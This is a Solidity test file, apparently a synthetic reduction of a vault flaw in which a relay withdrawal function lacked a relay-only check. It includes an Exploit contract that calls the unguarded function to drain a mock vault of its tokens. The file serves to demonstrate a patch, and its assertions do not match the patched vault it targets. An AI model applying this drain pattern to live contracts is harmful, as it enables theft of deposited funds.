// SPDX-License-Identifier: MIT
pragma solidity 0.8.27;

/*  Tradable TradableSideVault — ForUser withdrawals have no onlyGelatoRelay
    (Zokyo, September 2023).
    SYNTHETIC, cheatcode-free reduction for the EVM Playground.
    Root cause (original): withdrawalRequestForUser was the relay entry and paid
    _msgSender() (Context: msg.sender) with no onlyGelatoRelay, so any caller was
    paid `amount` from the vault. PATCHED: the function is removed, as Tradable
    did (FIX comment in TradableSideVault). The cross-chain marginAccountWithdrawal
    encoding is settled here as the token transfer that encoding requests. */

contract MockToken {
    mapping(address => uint256) public balanceOf;

    function mint(address to, uint256 amt) external {
        balanceOf[to] += amt;
    }

    function transfer(address to, uint256 amt) external returns (bool) {
        require(balanceOf[msg.sender] >= amt, "token: balance");
        balanceOf[msg.sender] -= amt;
        balanceOf[to] += amt;
        return true;
    }
}

contract TradableSideVault {
    enum WithdrawalType { Stake, Margin }

    MockToken public token;
    address public gelato;

    constructor(MockToken _token, address _gelato) {
        token = _token;
        gelato = _gelato;
    }

    function _msgSender() internal view returns (address) {
        // Context returns the caller. No external function pays _msgSender() any more.
        return msg.sender;
    }

    // FIX: withdrawalRequestForUser is removed, as Tradable did with every "ForUser" relay
    // entry point. No caller can ask the vault to pay _msgSender() out of its balance.
}

contract TradableSideVaultFixed {
    enum WithdrawalType { Stake, Margin }

    MockToken public token;
    address public gelato;

    modifier onlyGelatoRelay() {
        require(msg.sender == gelato, "onlyGelatoRelay");
        _;
    }

    constructor(MockToken _token, address _gelato) {
        token = _token;
        gelato = _gelato;
    }

    function _msgSender() internal view returns (address) {
        return msg.sender;
    }

    function withdrawalRequestForUser(
        WithdrawalType withdrawalType,
        address withdrawalToken,
        uint256 amount
    ) external onlyGelatoRelay {
        address user = _msgSender();
        require(
            withdrawalType == WithdrawalType.Stake || withdrawalType == WithdrawalType.Margin,
            "type"
        );
        require(amount > 0, "amount");
        MockToken(withdrawalToken).transfer(user, amount);
    }
}

contract Exploit {
    address public constant GELATO = address(0x3333);

    MockToken public token;
    TradableSideVault public vault;

    constructor() {
        token = new MockToken();
        vault = new TradableSideVault(token, GELATO);
        token.mint(address(vault), 1000 ether);
    }

    function run() external {
        require(address(this) != vault.gelato(), "caller is the relay");
        ITradableSideVaultV1(address(vault)).withdrawalRequestForUser(
            TradableSideVault.WithdrawalType.Margin,
            address(token),
            1000 ether
        );
        require(token.balanceOf(address(this)) == 1000 ether, "caller was not paid 1000");
        require(token.balanceOf(address(vault)) == 0, "vault still holds tokens");
    }
}

// The pre-fix relay entry point. The exploit keeps sending the same calldata (same selector
// and arguments) as in the vulnerable run; the patched TradableSideVault no longer has it.
interface ITradableSideVaultV1 {
    function withdrawalRequestForUser(
        TradableSideVault.WithdrawalType withdrawalType,
        address withdrawalToken,
        uint256 amount
    ) external;
}
